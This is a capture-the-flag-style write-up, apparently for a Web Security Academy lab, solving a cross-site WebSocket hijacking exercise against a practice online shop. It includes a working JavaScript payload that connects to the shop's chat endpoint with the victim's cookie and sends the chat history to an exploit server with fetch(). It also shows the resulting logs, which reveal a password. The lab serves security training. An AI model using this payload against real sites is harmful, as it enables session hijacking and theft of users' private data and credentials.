# Lab: Cross-site WebSocket hijacking

### Instructions

This online shop has a live chat feature implemented using WebSockets.

To solve the lab, use the exploit server to host an HTML/JavaScript payload that uses a cross-site WebSocket hijacking attack to exfiltrate the victim's chat history, then use this gain access to their account.

Note:

To prevent the Academy platform being used to attack third parties, our firewall blocks interactions between the labs and arbitrary external systems. To solve the lab, you must use the provided exploit server and/or Burp Collaborator's default public server.

### Solution

While I do not have Burp Pro, we should be able to solve this lab using the provided exploit server.

This was a new attack for me, so I had lots of help from various resources, but at the end of the day it mostly boils down to a CSRF vulnerability in the application websocket handshake. 

We can intercept a chat in Burp and view our message:

```json
{"message":"testing"}
```

We can send this to Repeater, click the pencil icon and find our message and hit clone.

This shows us further details:

```
GET /chat HTTP/1.1
Host: 0a5300d5032a168180f83f2e004800c3.web-security-academy.net
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Sec-WebSocket-Version: 13
Origin: https://0a5300d5032a168180f83f2e004800c3.web-security-academy.net
Sec-WebSocket-Key: p5mhHvVFuaom1za12f/t5Q==
Connection: keep-alive, Upgrade
Cookie: session=E524yvIMEEJSINRdUatIn0Akxe0LO6FT
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: websocket
Sec-Fetch-Site: same-origin
Pragma: no-cache
Cache-Control: no-cache
Upgrade: websocket
```

We see a session cookie assigned here and note there are no CSRF tokens or other checks in place.

Normally a cross-origin page can’t just read your session data, but WebSocket handshakes are an exception: the browser still attaches cookies even when the connecting page is on a totally different origin, and there’s no same-origin check stopping it. So as long as the server doesn’t validate Origin or require a token, any page on the internet can open a WebSocket to /chat using the victim’s cookie and get treated as that logged-in user.

We can create a document in the exploit server:

```html
<script>
    var ws = new WebSocket('wss://0a5300d5032a168180f83f2e004800c3.web-security-academy.net/chat');

    ws.onopen = function() {
        ws.send('READY');
    };

    ws.onmessage = function(event) {
        fetch('https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?history=' + encodeURIComponent(event.data));
    };
</script>
```

And click "Deliver to victim"

This connects to the chat as the victim, sends READY (the same thing the real chat client sends to ask for its history), and whatever comes back gets forwarded straight to our own exploit server via a normal fetch request and no Collaborator needed since we’re just logging it ourselves.

We can then view the logs and find:

```
10.0.3.22       2026-12-07 22:29:02 +0000 "GET /exploit/ HTTP/1.1" 200 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
10.0.3.22       2026-12-07 22:29:02 +0000 "GET /log?history=%7B%22user%22%3A%22Hal%20Pline%22%2C%22content%22%3A%22Hello%2C%20how%20can%20I%20help%3F%22%7D HTTP/1.1" 200 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
10.0.3.22       2026-12-07 22:29:02 +0000 "GET /log?history=%7B%22user%22%3A%22You%22%2C%22content%22%3A%22I%20forgot%20my%20password%22%7D HTTP/1.1" 200 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
10.0.3.22       2026-12-07 22:29:02 +0000 "GET /log?history=%7B%22user%22%3A%22Hal%20Pline%22%2C%22content%22%3A%22No%20problem%20carlos%2C%20it%26apos%3Bs%20oddi6drib2kc16dahpz3%22%7D HTTP/1.1" 200 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
10.0.3.22       2026-12-07 22:29:02 +0000 "GET /log?history=%7B%22user%22%3A%22You%22%2C%22content%22%3A%22Thanks%2C%20I%20hope%20this%20doesn%26apos%3Bt%20come%20back%20to%20bite%20me!%22%7D HTTP/1.1" 200 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
10.0.3.22       2026-12-07 22:29:02 +0000 "GET /log?history=%7B%22user%22%3A%22CONNECTED%22%2C%22content%22%3A%22-
```

Decoding this we see that user carlos forgot his password and we find the message:

```
"user":"Hal Pline","content":"No problem carlos, it's oddi6drib2kc16dahpz3"
```

We can login with these credentials to solve the lab.

### Python Solution

Skipping automation for this lab. Doesn't seem very practical (or helpful).